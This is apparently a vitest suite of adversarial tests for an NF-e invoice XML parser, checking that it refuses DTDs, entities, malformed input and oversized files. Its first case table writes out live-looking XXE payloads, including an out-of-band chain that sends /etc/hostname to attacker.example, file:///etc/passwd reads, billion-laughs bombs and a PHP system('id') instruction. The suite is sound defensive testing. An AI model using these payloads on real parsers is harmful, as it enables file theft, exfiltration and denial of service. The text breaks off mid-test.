/**
 * NF-e upload parser — adversarial and contract tests.
 *
 * Target: src/modules/nfe (scanner-first parser with optional DOMParser cross-check).
 * Requirements source: validation/nfe-threat-model.md, controls C1–C10 and the
 * acceptance checks of its section 8 (numbers quoted in test names as "TM 8.n").
 *
 * It complements the module-local suite in src/modules/nfe/__tests__/nfe.test.ts
 * and lives under tests/unit/** so that `npm test` always collects it.
 *
 * Scope rules honoured here:
 *  - Synthetic data only. CNPJs are in the reserved 99.xxx.xxx block.
 *  - No tax is computed or asserted. Amounts are compared as DECLARED strings;
 *    contabench is the only tax engine.
 *  - Tests named "closed gap" were `it.fails` markers in the first pass; the
 *    implementation now meets them and they are ordinary assertions.
 */
import { readdirSync, readFileSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";
import type { DomDocumentLike, DomNodeLike, DomParserLike } from "../../src/modules/nfe/dom-adapter";
import {
  CNPJ_MASK,
  CPF_MASK,
  DEFAULT_LIMITS,
  draftOracleFacts,
  fromCentavos,
  maskAccessKey,
  parseNfeBytes,
  parseNfeXml,
  percentToFraction,
  readNfeFile,
  scrubFreeText,
  sumCentavos,
  toCentavos,
} from "../../src/modules/nfe/index";
import { messageFor, resolveLimits, utf8Length } from "../../src/modules/nfe/limits";
import type { NfeErrorCode, NfeParseResult, NfeSummary, XNode } from "../../src/modules/nfe/types";
import { decodeEntities, scanXml } from "../../src/modules/nfe/xml-scan";

// ---------------------------------------------------------------------------
// Helpers and synthetic documents
// ---------------------------------------------------------------------------

const MODULE_DIR = resolve(dirname(fileURLToPath(import.meta.url)), "..", "..", "src", "modules", "nfe");
const fixture = (name: string) => readFileSync(join(MODULE_DIR, "fixtures", name), "utf8");
const NFE55 = fixture("nfe55-procnfe-synthetic.xml");
const NFCE65 = fixture("nfce65-cpf-synthetic.xml");

const NS = "http://www.portalfiscal.inf.br/nfe";
const DECL = `<?xml version="1.0" encoding="UTF-8"?>`;
const enc = new TextEncoder();

type Code = NfeErrorCode | "OK";
const code = (r: NfeParseResult): Code => (r.ok ? "OK" : r.error.code);
function ok(r: NfeParseResult) {
  if (!r.ok) throw new Error(`expected ok, got ${r.error.code}`);
  return r;
}
/** Scanner only, so results do not depend on whether the runtime has a DOMParser. */
const parse = (xml: string, limits?: Partial<typeof DEFAULT_LIMITS>) => parseNfeXml(xml, { crossCheck: "scanner", limits });

interface MiniOpts {
  ns?: string | null;
  mod?: string;
  ide?: string;
  inf?: string;
  infAttrs?: string;
  xProd?: string;
  prod?: string;
  imposto?: string;
  dets?: string;
  after?: string;
}
/** Smallest document the extractor accepts, with injection points. */
function mini(o: MiniOpts = {}): string {
  const ns = o.ns === null ? "" : ` xmlns="${o.ns ?? NS}"`;
  const det =
    o.dets ??
    `<det nItem="1"><prod><xProd>${o.xProd ?? "PARAFUSO"}</xProd><vProd>1.00</vProd>${o.prod ?? ""}</prod>${
      o.imposto ? `<imposto>${o.imposto}</imposto>` : ""
    }</det>`;
  return `<NFe${ns}><infNFe versao="4.00"${o.infAttrs ?? ""}><ide><mod>${o.mod ?? "55"}</mod>${o.ide ?? ""}</ide>${o.inf ?? ""}${det}${
    o.after ?? ""
  }</infNFe></NFe>`;
}
const doc = (o: MiniOpts = {}, prolog = "") => `${DECL}${prolog}${mini(o)}`;
const xProdOf = (r: NfeParseResult) => ok(r).summary.items[0].xProd;

/** Everything identifying in the two fixtures. None of it may survive parsing (TM 8.6). */
const FIXTURE_PII = [
  "99000123000190",
  "99000456000119",
  "99000789000148",
  "99.000.456/0001-19",
  "11144477735",
  "111.444.777-35",
  "MOVEIS FICTICIOS",
  "COMPRADORA IMAGINARIA",
  "MERCADINHO DE MENTIRA",
  "FULANO",
  "RUA INVENTADA",
  "AVENIDA FICTICIA",
  "CAMPINAS",
  "01000000",
  "13000000",
  "111222333444",
  "555666777888",
  "999888777666",
  "1130000000",
  "compras@",
  "example",
  "@",
  "000001234",
  "12345678",
  "87654321",
  "135260000000001",
  "35260699000123000190550010000012341123456780",
  "35260699000789000148650010000000991876543210",
  "U1lOVEhFVElD",
  "MES-001",
  "7890000000017",
  "SOMI-FIXTURE",
  "Dados sinteticos",
  "Autorizado o uso",
];

function cnpjCheckDigitsOk(cnpj: string): boolean {
  if (!/^[0-9]{14}$/.test(cnpj)) return false;
  const dv = (len: number) => {
    let sum = 0;
    let w = len - 7;
    for (let i = 0; i < len; i++) {
      sum += Number(cnpj[i]) * w;
      w = w === 2 ? 9 : w - 1;
    }
    const r = sum % 11;
    return r < 2 ? 0 : 11 - r;
  };
  return dv(12) === Number(cnpj[12]) && dv(13) === Number(cnpj[13]);
}

/** Fake DOM built from the scanner's own tree: exercises the adapter without a browser. */
function toDom(node: XNode): DomNodeLike {
  const kids: DomNodeLike[] = [];
  if (node.text) kids.push({ nodeType: 3, nodeName: "#text", nodeValue: node.text, childNodes: [] });
  kids.push({ nodeType: 8, nodeName: "#comment", nodeValue: "ignored", childNodes: [] });
  for (const c of node.children) kids.push(toDom(c));
  return {
    nodeType: 1,
    nodeName: `ns:${node.name}`,
    localName: node.name,
    namespaceURI: node.ns,
    childNodes: kids,
    attributes: [{ name: "xmlns", value: "urn:x" }, ...Object.keys(node.attrs).map((k) => ({ name: k, value: node.attrs[k] }))],
  };
}
interface Spy extends DomParserLike {
  calls: number;
  mimes: string[];
  inputs: string[];
}
function fakeDom(mutate?: (root: XNode) => void, extra: Partial<DomDocumentLike> = {}, mutateDom?: (el: DomNodeLike) => void): Spy {
  const spy: Spy = {
    calls: 0,
    mimes: [],
    inputs: [],
    parseFromString(text, mime) {
      spy.calls++;
      spy.mimes.push(mime);
      spy.inputs.push(text);
      const root = scanXml(text, resolveLimits());
      if (mutate) mutate(root);
      const el = toDom(root);
      if (mutateDom) mutateDom(el);
      return { doctype: null, documentElement: el, childNodes: [el], getElementsByTagName: () => [], ...extra };
    },
  };
  return spy;
}
function visit(n: XNode, f: (n: XNode) => void): void {
  f(n);
  n.children.forEach((c) => visit(c, f));
}

// ---------------------------------------------------------------------------
// 1. DTD / XXE / entity expansion (C1)
// ---------------------------------------------------------------------------

describe("C1 — DTD, XXE and entity-expansion payloads are refused before any parser sees them", () => {
  const laughs = (() => {
    let dtd = `<!ENTITY l0 "lol">`;
    for (let i = 1; i <= 10; i++) dtd += `<!ENTITY l${i} "${`&l${i - 1};`.repeat(10)}">`;
    return `<!DOCTYPE lolz [${dtd}]>`;
  })();
  const quadratic = (entityChars: number, refs: number) =>
    `${DECL}<!DOCTYPE NFe [<!ENTITY a "${"A".repeat(entityChars)}">]>${mini({ xProd: "&a;".repeat(refs) })}`;

  const cases: [string, string, NfeErrorCode][] = [
    ["internal entity", `${DECL}<!DOCTYPE NFe [<!ENTITY x "EXPANDED">]>${mini({ xProd: "&x;" })}`, "FORBIDDEN_DTD"],
    ["external SYSTEM entity, file:", `${DECL}<!DOCTYPE NFe [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>${mini({ xProd: "&xxe;" })}`, "FORBIDDEN_DTD"],
    ["external SYSTEM entity, http:", `${DECL}<!DOCTYPE NFe [<!ENTITY xxe SYSTEM "http://attacker.example/x">]>${mini({ xProd: "&xxe;" })}`, "FORBIDDEN_DTD"],
    ["external PUBLIC entity", `${DECL}<!DOCTYPE NFe [<!ENTITY xxe PUBLIC "-//A//B" "http://attacker.example/x">]>${mini()}`, "FORBIDDEN_DTD"],
    ["parameter entity", `${DECL}<!DOCTYPE NFe [<!ENTITY % p SYSTEM "http://attacker.example/p.dtd"> %p;]>${mini()}`, "FORBIDDEN_DTD"],
    ["out-of-band exfiltration chain", `${DECL}<!DOCTYPE NFe [<!ENTITY % f SYSTEM "file:///etc/hostname"><!ENTITY % e "<!ENTITY &#x25; s SYSTEM 'http://attacker.example/?%f;'>">%e;%s;]>${mini()}`, "FORBIDDEN_DTD"],
    ["external DTD (SYSTEM)", `${DECL}<!DOCTYPE NFe SYSTEM "http://attacker.example/evil.dtd">${mini()}`, "FORBIDDEN_DTD"],
    ["external DTD (PUBLIC)", `${DECL}<!DOCTYPE NFe PUBLIC "-//W3C//DTD XHTML 1.0//EN" "http://attacker.example/x.dtd">${mini()}`, "FORBIDDEN_DTD"],
    ["empty DOCTYPE", `${DECL}<!DOCTYPE NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE with newline after keyword", `${DECL}<!DOCTYPE\n NFe [<!ENTITY x "E">]>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE with tab after <!", `${DECL}<!\tDOCTYPE NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE with newline after <!", `${DECL}<!\nDOCTYPE NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["lower-case doctype", `${DECL}<!doctype NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["mixed-case DocType", `${DECL}<!DocType NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE without XML declaration", `<!DOCTYPE NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE after BOM", `\uFEFF<!DOCTYPE NFe>${mini()}`, "FORBIDDEN_DTD"],
    ["DOCTYPE after the root element", `${doc()}<!DOCTYPE NFe>`, "FORBIDDEN_DTD"],
    ["DOCTYPE inside the root element", doc({ inf: `<!DOCTYPE x>` }), "FORBIDDEN_DTD"],
    ["DOCTYPE hidden in a comment", `${DECL}<!-- <!DOCTYPE x [<!ENTITY a "b">]> -->${mini()}`, "FORBIDDEN_DTD"],
    ["ENTITY hidden in CDATA", doc({ inf: `<x><![CDATA[<!ENTITY a "b">]]></x>` }), "FORBIDDEN_DTD"],
    ["bare <!ENTITY", `${DECL}<!ENTITY a "b">${mini()}`, "FORBIDDEN_DTD"],
    ["bare <!ELEMENT", `${DECL}<!ELEMENT NFe ANY>${mini()}`, "FORBIDDEN_DTD"],
    ["bare <!ATTLIST", `${DECL}<!ATTLIST det nItem CDATA "1">${mini()}`, "FORBIDDEN_DTD"],
    ["bare <!NOTATION", `${DECL}<!NOTATION n SYSTEM "x">${mini()}`, "FORBIDDEN_DTD"],
    ["unknown markup declaration", `${DECL}<!FOO bar>${mini()}`, "FORBIDDEN_DTD"],
    ["conditional section", doc({ inf: `<![INCLUDE[ x ]]>` }), "FORBIDDEN_DTD"],
    ["billion laughs, 10 levels x 10", `${DECL}${laughs}${mini({ xProd: "&l10;" })}`, "FORBIDDEN_DTD"],
    ["quadratic blowup 200,000 x 2,000 (TM 3.2)", quadratic(200_000, 2_000), "FORBIDDEN_DTD"],
    ["quadratic blowup 100,000 x 1,000 (TM 3.2)", quadratic(100_000, 1_000), "FORBIDDEN_DTD"],
    ["quadratic blowup 50,000 x 2,000 (TM 3.2)", quadratic(50_000, 2_000), "FORBIDDEN_DTD"],
    ["quadratic blowup 1,000 x 60,000 (TM 3.2)", quadratic(1_000, 60_000), "FORBIDDEN_DTD"],
    ["undeclared general entity in text", doc({ xProd: "&xxe;" }), "FORBIDDEN_ENTITY"],
    ["undeclared entity in an attribute", doc().replace('nItem="1"', 'nItem="&x;"'), "FORBIDDEN_ENTITY"],
    ["HTML entity &nbsp;", doc({ xProd: "&nbsp;" }), "FORBIDDEN_ENTITY"],
    ["HTML entity &copy;", doc({ xProd: "&copy;" }), "FORBIDDEN_ENTITY"],
    ["bare ampersand", doc({ xProd: "A & B" }), "FORBIDDEN_ENTITY"],
    ["unterminated reference", doc({ xProd: "&amp" }), "FORBIDDEN_ENTITY"],
    ["wrong-case predefined entity", doc({ xProd: "&AMP;" }), "FORBIDDEN_ENTITY"],
    ["empty reference", doc({ xProd: "&;" }), "FORBIDDEN_ENTITY"],
    ["empty numeric reference", doc({ xProd: "&#;" }), "FORBIDDEN_ENTITY"],
    ["empty hex reference", doc({ xProd: "&#x;" }), "FORBIDDEN_ENTITY"],
    ["upper-case hex marker", doc({ xProd: "&#X41;" }), "FORBIDDEN_ENTITY"],
    ["parameter-entity syntax in text is not an entity but '&' form is", doc({ xProd: "&%p;" }), "FORBIDDEN_ENTITY"],
    ["prototype-named entity: constructor", doc({ xProd: "&constructor;" }), "FORBIDDEN_ENTITY"],
    ["prototype-named entity: __proto__", doc({ xProd: "&__proto__;" }), "FORBIDDEN_ENTITY"],
    ["prototype-named entity: toString", doc({ xProd: "&toString;" }), "FORBIDDEN_ENTITY"],
    ["over-long reference body", doc({ xProd: `&${"a".repeat(40)};` }), "FORBIDDEN_ENTITY"],
    ["character reference to NUL", doc({ xProd: "&#0;" }), "FORBIDDEN_CHAR"],
    ["character reference to a C0 control", doc({ xProd: "&#x1;" }), "FORBIDDEN_CHAR"],
    ["character reference to a surrogate", doc({ xProd: "&#xD800;" }), "FORBIDDEN_CHAR"],
    ["character reference to U+FFFE", doc({ xProd: "&#xFFFE;" }), "FORBIDDEN_CHAR"],
    ["character reference beyond Unicode", doc({ xProd: "&#x110000;" }), "FORBIDDEN_CHAR"],
    ["decimal character reference beyond Unicode", doc({ xProd: "&#9999999;" }), "FORBIDDEN_CHAR"],
    ["raw NUL", doc({ xProd: "A\u0000B" }), "FORBIDDEN_CHAR"],
    ["raw C0 control", doc({ xProd: "A\u0001B" }), "FORBIDDEN_CHAR"],
    ["raw vertical tab", doc({ xProd: "A\u000BB" }), "FORBIDDEN_CHAR"],
    ["raw U+FFFF", doc({ xProd: "A\uFFFFB" }), "FORBIDDEN_CHAR"],
    ["xml-stylesheet PI in the prolog", doc({}, `<?xml-stylesheet type="text/xsl" href="http://attacker.example/x.xsl"?>`), "FORBIDDEN_PI"],
    ["PI inside an element", doc({ inf: `<?php system("id"); ?>` }), "FORBIDDEN_PI"],
    ["PI after the root", `${doc()}<?pi x?>`, "FORBIDDEN_PI"],
    ["second XML declaration", `${DECL}${doc()}`, "FORBIDDEN_PI"],
    ["XML declaration not at byte 0", `\n${doc()}`, "FORBIDDEN_PI"],
    ["XInclude 2001 namespace", doc({ inf: `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="file:///etc/passwd" parse="text"/>` }), "FORBIDDEN_XINCLUDE"],
    ["XInclude 2003 namespace", doc({ inf: `<xi:include xmlns:xi="http://www.w3.org/2003/XInclude" href="http://attacker.example/"/>` }), "FORBIDDEN_XINCLUDE"],
    ["UTF-16 declared", `<?xml version="1.0" encoding="UTF-16"?>${mini()}`, "FORBIDDEN_ENCODING"],
    ["UTF-7 declared", `<?xml version="1.0" encoding="UTF-7"?>${mini()}`, "FORBIDDEN_ENCODING"],
    ["ISO-8859-1 declared", `<?xml version="1.0" encoding="ISO-8859-1"?>${mini()}`, "FORBIDDEN_ENCODING"],
    ["windows-1252 declared", `<?xml version='1.0' encoding='windows-1252'?>${mini()}`, "FORBIDDEN_ENCODING"],
  ];

  it.each(cases)("%s", (_name, xml, expected) => {
    const spy = fakeDom();
    const r = parseNfeXml(xml, { crossCheck: spy });
    expect(code(r)).toBe(expected);
    // TM 8.1: a hostile document never reaches DOMParser.
    expect(spy.calls).toBe(0);
    // C9: the result is a code plus a constant message — nothing from the document.
    expect(r).toEqual({ ok: false, error: { code: expected, message: messageFor(expected) } });
    // Same verdict without the cross-check and through the bytes entry point.
    expect(code(parse(xml))).toBe(expected);
    expect(code(parseNfeBytes(enc.encode(xml), { crossCheck: "scanner" }))).toBe(expected);
  });

  it("has enough hostile cases to be meaningful", () => {
    expect(cases.length).toBeGreaterThanOrEqual(60);
  });

  it("never expands: predefined and numeric references decode exactly once", () => {
    // "&#38;lt;" is the text "&lt;", not "<"; a second decoding pass would be an expansion primitive.
    expect(xProdOf(parse(doc({ xProd: "&#38;lt;b&#38;#60;" })))).toBe("&lt;b&#60;");
    expect(xProdOf(parse(doc({ xProd: "&amp;amp;" })))).toBe("&amp;");
    expect(xProdOf(parse(doc({ xProd: "&lt;&gt;&amp;&quot;&apos;&#65;&#x42;&#x1F600;" })))).toBe(`<>&"'AB\u{1F600}`);
  });

  it("numeric references give no amplification (100,000 x &#65;)", () => {
    const r = ok(parse(doc({ inf: `<x>${"&#65;".repeat(100_000)}</x>` })));
    // The 4,096-char per-element cap bounds what is kept regardless of input length.
    expect(JSON.stringify(r).length).toBeLessThan(5_000);
  });

  it("references inside comments are inert and not decoded", () => {
    expect(code(parse(doc({ inf: `<!-- &xxe; &#0; <?pi?> -->` })))).toBe("OK");
  });

  it("decodeEntities rejects by throwing a coded reject, never by returning input", () => {
    expect(decodeEntities("sem referencias")).toBe("sem referencias");
    expect(decodeEntities("a &lt;&gt;&amp;&quot;&apos; &#65;&#x42;")).toBe(`a <>&"' AB`);
    for (const bad of ["&xxe;", "&", "&;", "&constructor;", "&hasOwnProperty;", "&#xZZ;", "&#-1;", "&# 65;", "&lt"]) {
      let thrown: unknown = null;
      try {
        decodeEntities(bad);
      } catch (e) {
        thrown = e;
      }
      expect((thrown as { code?: string } | null)?.code, bad).toBe("FORBIDDEN_ENTITY");
    }
  });
});

// ---------------------------------------------------------------------------
// 2. Malformed input (C4, C9)
// ---------------------------------------------------------------------------

describe("malformed and non-NF-e input is rejected with a fixed code", () => {
  const cases: [string, string, NfeErrorCode][] = [
    ["empty string", "", "EMPTY"],
    ["whitespace only", " \r\n\t ", "EMPTY"],
    ["BOM only", "\uFEFF", "EMPTY"],
    ["unclosed element (TM 3.3)", "<NFe><infNFe></NFe>", "MALFORMED"],
    ["two roots (TM 3.3)", "<a/><b/>", "MALFORMED"],
    ["text before root (TM 3.3)", "junk<a/>", "MALFORMED"],
    ["text after root", `${doc()}trailing`, "MALFORMED"],
    ["crossed tags", `${DECL}<NFe><infNFe></NFe></infNFe>`, "MALFORMED"],
    ["unclosed root", `${DECL}<NFe><infNFe>`, "MALFORMED"],
    ["close tag without open", "</NFe>", "MALFORMED"],
    ["close-tag case mismatch", "<NFe></nfe>", "MALFORMED"],
    ["close-tag prefix mismatch", `<a:NFe xmlns:a="${NS}" xmlns:b="${NS}"></b:NFe>`, "MALFORMED"],
    ["attributes on a close tag", `<NFe></NFe x="1">`, "MALFORMED"],
    ["duplicate attribute", doc().replace('nItem="1"', 'nItem="1" nItem="2"'), "MALFORMED"],
    ["unquoted attribute", doc().replace('nItem="1"', "nItem=1"), "MALFORMED"],
    ["attribute without value", doc().replace('nItem="1"', "nItem"), "MALFORMED"],
    ["unterminated attribute value", `<NFe a="1>`, "MALFORMED"],
    ["'<' inside an attribute value", doc().replace('nItem="1"', 'nItem="<"'), "MALFORMED"],
    ["attributes not separated by whitespace", `<NFe a="1"b="2"/>`, "MALFORMED"],
    ["element name starting with a digit", "<1a/>", "MALFORMED"],
    ["element name with two colons", "<a:b:c/>", "MALFORMED"],
    ["space before element name", "< NFe/>", "MALFORMED"],
    ["stray slash in start tag", "<NFe / >", "MALFORMED"],
    ["unterminated start tag", "<NFe", "MALFORMED"],
    ["unterminated comment", `${doc()}<!-- x`, "MALFORMED"],
    ["'--' inside a comment", doc({ inf: "<!-- a -- b -->" }), "MALFORMED"],
    ["unterminated CDATA", doc({ inf: "<x><![CDATA[abc</x>" }), "MALFORMED"],
    ["CDATA outside the root", `${DECL}<![CDATA[x]]>${mini()}`, "MALFORMED"],
    ["']]>' in character data", doc({ xProd: "a ]]> b" }), "MALFORMED"],
    ["XML declaration with unknown pseudo-attribute", `<?xml version="1.0" foo="bar"?>${mini()}`, "MALFORMED"],
    ["XML declaration without version", `<?xml encoding="UTF-8"?>${mini()}`, "MALFORMED"],
    ["XML declaration with version 2.0", `<?xml version="2.0"?>${mini()}`, "MALFORMED"],
    ["XML declaration with version 1.1", `<?xml version="1.1" encoding="UTF-8"?>${mini()}`, "MALFORMED"],
    ["XML declaration with mismatched quotes", `<?xml version="1.0'?>${mini()}`, "MALFORMED"],
    ["binary header", "MZ\u0090 this is not xml", "MALFORMED"],
    ["PDF header", "%PDF-1.7 not xml", "MALFORMED"],
    ["JSON", `{"NFe":{"infNFe":{}}}`, "MALFORMED"],
    ["UTF-7 encoded markup stays literal", "+ADw-NFe+AD4-", "MALFORMED"],
    ["HTML document", "<html><body><script>alert(1)</script></body></html>", "NOT_NFE"],
    ["SVG with script", `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`, "NOT_NFE"],
    ["NFS-e-like root", `${DECL}<CompNfse><Nfse/></CompNfse>`, "NOT_NFE"],
    ["CT-e root", `${DECL}<cteProc><CTe><infCte/></CTe></cteProc>`, "NOT_NFE"],
    ["event root", `${DECL}<procEventoNFe><evento/></procEventoNFe>`, "NOT_NFE"],
    ["lower-case root", `${DECL}${mini().replace("<NFe", "<nfe").replace("</NFe>", "</nfe>")}`, "NOT_NFE"],
    ["infNFe as root", `${DECL}<infNFe><ide><mod>55</mod></ide><det nItem="1"/></infNFe>`, "NOT_NFE"],
    ["NFe without infNFe (TM 8.4)", `${DECL}<NFe xmlns="${NS}"/>`, "NOT_NFE"],
    ["nfeProc without NFe", `${DECL}<nfeProc xmlns="${NS}"><protNFe/></nfeProc>`, "NOT_NFE"],
    ["NFe buried too deep in nfeProc", `${DECL}<nfeProc xmlns="${NS}"><a><b>${mini()}</b></a></nfeProc>`, "NOT_NFE"],
    ["NFe without ide/mod", `${DECL}<NFe xmlns="${NS}"><infNFe><det nItem="1"/></infNFe></NFe>`, "NOT_NFE"],
    ["NFe without items", `${DECL}<NFe xmlns="${NS}"><infNFe><ide><mod>55</mod></ide></infNFe></NFe>`, "NOT_NFE"],
    ["two infNFe in one NFe (TM 8.4)", `${DECL}<NFe xmlns="${NS}"><infNFe/><infNFe/></NFe>`, "MALFORMED"],
    ["two infNFe in the NFe of an nfeProc", `${DECL}<nfeProc xmlns="${NS}">${mini().replace("</NFe>", "<infNFe/></NFe>")}</nfeProc>`, "MALFORMED"],
    ["batch with two notes", `${DECL}<enviNFe xmlns="${NS}">${mini()}${mini()}</enviNFe>`, "MULTIPLE_NFE"],
    ["nfeProc wrapping two notes", `${DECL}<nfeProc xmlns="${NS}">${mini()}${mini()}</nfeProc>`, "MULTIPLE_NFE"],
    ["CT-e model 57", doc({ mod: "57" }), "UNSUPPORTED_MODEL"],
    ["model 01", doc({ mod: "01" }), "UNSUPPORTED_MODEL"],
    ["model with trailing junk", doc({ mod: "55x" }), "UNSUPPORTED_MODEL"],
  ];

  it.each(cases)("%s", (_name, xml, expected) => {
    const r = parse(xml);
    expect(code(r)).toBe(expected);
    expect(r).toEqual({ ok: false, error: { code: expected, message: messageFor(expected) } });
  });

  it("never throws, whatever it is handed", () => {
    const junk = ["<", "<<", "</", "</>", "<>", "<a", "<a ", "<a b", "<a b=", '<a b="', "<a/><", "&", "<a>&#;</a>", "<!", "<!-", "<!--", "<?", "<?xml", "<?xml ", "<![CDATA[", "]]>", "\uFEFF<", "<a></a></a>", "\u2028", "<a\u00A0b='1'/>"];
    for (const j of junk) expect(parse(j).ok, JSON.stringify(j)).toBe(false);
    const misuse: unknown[] = [null, undefined, 42, {}, { length: 3 }, [], ["<NFe/>"], Symbol.iterator, () => "<NFe/>", new Uint8Array(4)];
    for (const m of misuse) {
      const r = parseNfeXml(m as string);
      expect(r.ok).toBe(false);
    }
    expect(parseNfeBytes("<NFe/>" as unknown as Uint8Array).ok).toBe(false);
  });

  it("closed gap: the byte and file entry points return a coded rejection for any non-Uint8Array or null options", async () => {
    const misuse: unknown[] = [null, undefined, 42, "<NFe/>", {}, { byteLength: 3 }, [60, 97, 47, 62], new ArrayBuffer(4), new Uint16Array(4), new DataView(new ArrayBuffer(4))];
    for (const m of misuse) expect(code(parseNfeBytes(m as Uint8Array)), String(m)).toBe("READ_FAILED");
    const nil = null as unknown as undefined;
    expect(code(parseNfeBytes(enc.encode(doc()), nil))).toBe("OK");
    expect(code(parseNfeXml(doc(), nil))).toBe("OK");
    expect(code(parseNfeXml(doc(), 7 as unknown as undefined))).toBe("OK");
    expect(code(await readNfeFile({ size: 0, arrayBuffer: async () => new ArrayBuffer(0) }, nil))).toBe("EMPTY");
    // A subclass instance (Node's Buffer) is a Uint8Array and is accepted.
    expect(code(parseNfeBytes(Buffer.from(doc(), "utf8"), { crossCheck: "scanner" }))).toBe("OK");
  });

  it("every error message is a constant pt-BR sentence with no markup (C9)", () => {
    const codes: NfeErrorCode[] = [
      "EMPTY", "TOO_LARGE", "FILE_TYPE", "READ_FAILED", "FORBIDDEN_DTD", "FORBIDDEN_ENTITY", "FORBIDDEN_PI", "FORBIDDEN_ENCODING",
      "FORBIDDEN_CHAR", "FORBIDDEN_XINCLUDE", "MALFORMED", "LIMIT_DEPTH", "LIMIT_NODES", "LIMIT_ATTRS", "LIMIT_ITEMS", "NOT_NFE",
      "MULTIPLE_NFE", "UNSUPPORTED_MODEL", "PARSER_DISAGREEMENT", "WRONG_NAMESPACE", "DUPLICATE_ELEMENT",
    ];
    const seen = new Set<string>();
    for (const c of codes) {
      const m = messageFor(c);
      expect(typeof m, c).toBe("string");
      expect(m.length, c).toBeGreaterThan(5);
      expect(m, c).not.toMatch(/[<>&{}$]|undefined|null|Error|at \w+ \(/);
      seen.add(m);
    }
    expect(seen.size).toBe(codes.length);
  });

  it("an error result quotes nothing from the document (TM 8.3)", () => {
    const marker = "ZZSEGREDOZZ";
    const inputs = [
      `<a>&${marker};</a>`.replace(`&${marker};`, "&nope;") + marker,
      `<NFe><${marker}></NFe>`,
      `<NFe ${marker}="1" ${marker}="2"/>`,
      `<${marker}/>`,
      `<NFe><infNFe><ide><mod>${marker}</mod></ide><det/></infNFe></NFe>`,
      `<!DOCTYPE ${marker}>`,
      `<?${marker}?>`,
    ];
    for (const x of inputs) {
      const r = parse(x);
      expect(r.ok, x).toBe(false);
      expect(JSON.stringify(r), x).not.toContain(marker);
    }
  });
});

// ---------------------------------------------------------------------------
// 3. Size and resource limits (C2)
// ---------------------------------------------------------------------------

describe("C2 — oversize and resource-exhaustion input", () => {
  it("default limits are the documented ones and are frozen", () => {
    expect(DEFAULT_LIMITS).toEqual({ maxBytes: 2 * 1024 * 1024, maxDepth: 24, maxNodes: 120_000, maxAttrsPerElement: 16, maxItems: 990, maxTextChars: 4096 });
    expect(Object.isFrozen(DEFAULT_LIMITS)).toBe(true);
  });

  it("rejects one byte over the limit and accepts exactly the limit", () => {
    const base = doc({ inf: "<x></x>" });
    const pad = (total: number) => base.replace("<x></x>", `<x>${"a".repeat(total - base.length)}</x>`);
    const at = pad(DEFAULT_LIMITS.maxBytes);
    const over = pad(DEFAULT_LIMITS.maxBytes + 1);
    expect(enc.encode(at).byteLength).toBe(DEFAULT_LIMITS.maxBytes);
    expect(code(parse(at))).toBe("OK");
    expect(code(parse(over))).toBe("TOO_LARGE");
    expect(code(parseNfeBytes(enc.encode(over), { crossCheck: "scanner" }))).toBe("TOO_LARGE");
    // The 1 MiB + 1 case of TM 8.2, with the limit tightened to the threat model's figure.
    expect(code(parse(pad(1_048_577), { maxBytes: 1_048_576 }))).toBe("TOO_LARGE");
    expect(code(parse(pad(1_048_576), { maxBytes: 1_048_576 }))).toBe("OK");
  });

  it("measures UTF-8 bytes, not UTF-16 code units", () => {
    const multi = doc({ inf: `<x>${"é".repeat(400)}</x>` });
    expect(multi.length).toBeLessThan(1000);
    expect(enc.encode(multi).byteLength).toBeGreaterThan(1000);
    expect(code(parse(multi, { maxBytes: 1000 }))).toBe("TOO_LARGE");
    expect(code(parse(multi, { maxBytes: 2000 }))).toBe("OK");
    const astral = doc({ inf: `<x>${"\u{1F600}".repeat(200)}</x>` });
    expect(code(parse(astral, { maxBytes: astral.length + 300 }))).toBe("TOO_LARGE");
    expect(utf8Length("aé€\u{1F600}", 100)).toBe(1 + 2 + 3 + 4);
  });

  it("size is checked before content: an oversized hostile file is TOO_LARGE, not parsed", () => {
    const big = `<!DOCTYPE x>${"<a>".repeat(800_000)}`;
    expect(code(parse(big))).toBe("TOO_LARGE");
  });

  it("callers can tighten limits but never loosen them", () => {
    const r = resolveLimits({ maxBytes: 1e12, maxDepth: 9999, maxNodes: Infinity, maxAttrsPerElement: 1000, maxItems: 5000, maxTextChars: 1e9 });
    expect(r).toEqual(DEFAULT_LIMITS);
    for (const bad of [0, -1, NaN, Infinity, -Infinity]) expect(resolveLimits({ maxBytes: bad }).maxBytes, String(bad)).toBe(DEFAULT_LIMITS.maxBytes);
    expect(resolveLimits({ maxBytes: "1" as unknown as number }).maxBytes).toBe(DEFAULT_LIMITS.maxBytes);
    expect(resolveLimits({ maxDepth: 3.9 }).maxDepth).toBe(3);
    expect(resolveLimits({ maxItems: 10 }).maxItems).toBe(10);
    const over = doc({ inf: `<x>${"a".repeat(DEFAULT_LIMITS.maxBytes)}</x>` });
    expect(code(parse(over, { maxBytes: Number.MAX_SAFE_INTEGER }))).toBe("TOO_LARGE");
  });

  it("rejects nesting bombs without recursing", () => {
    const nest = (d: number) => `${DECL}${"<a>".repeat(d)}${"</a>".repeat(d)}`;
    expect(code(parse(nest(DEFAULT_LIMITS.maxDepth + 1)))).toBe("LIMIT_DEPTH");
    expect(code(parse(nest(5_000)))).toBe("LIMIT_DEPTH");
    expect(code(parse(nest(100_000)))).toBe("LIMIT_DEPTH");
    // Exactly at the limit the scanner accepts the shape (and then it is simply not an NF-e).
    expect(code(parse(nest(DEFAULT_LIMITS.maxDepth)))).toBe("NOT_NFE");
    expect(code(parse(doc(), { maxDepth: 4 }))).toBe("LIMIT_DEPTH");
    expect(code(parse(doc(), { maxDepth: 5 }))).toBe("OK");
  });

  it("rejects element floods", () => {
    expect(code(parse(`${DECL}<NFe>${"<a/>".repeat(DEFAULT_LIMITS.maxNodes)}</NFe>`))).toBe("LIMIT_NODES");
    expect(code(parse(doc(), { maxNodes: 7 }))).toBe("LIMIT_NODES");
    expect(code(parse(doc(), { maxNodes: 8 }))).toBe("OK");
  });

  it("rejects attribute floods", () => {
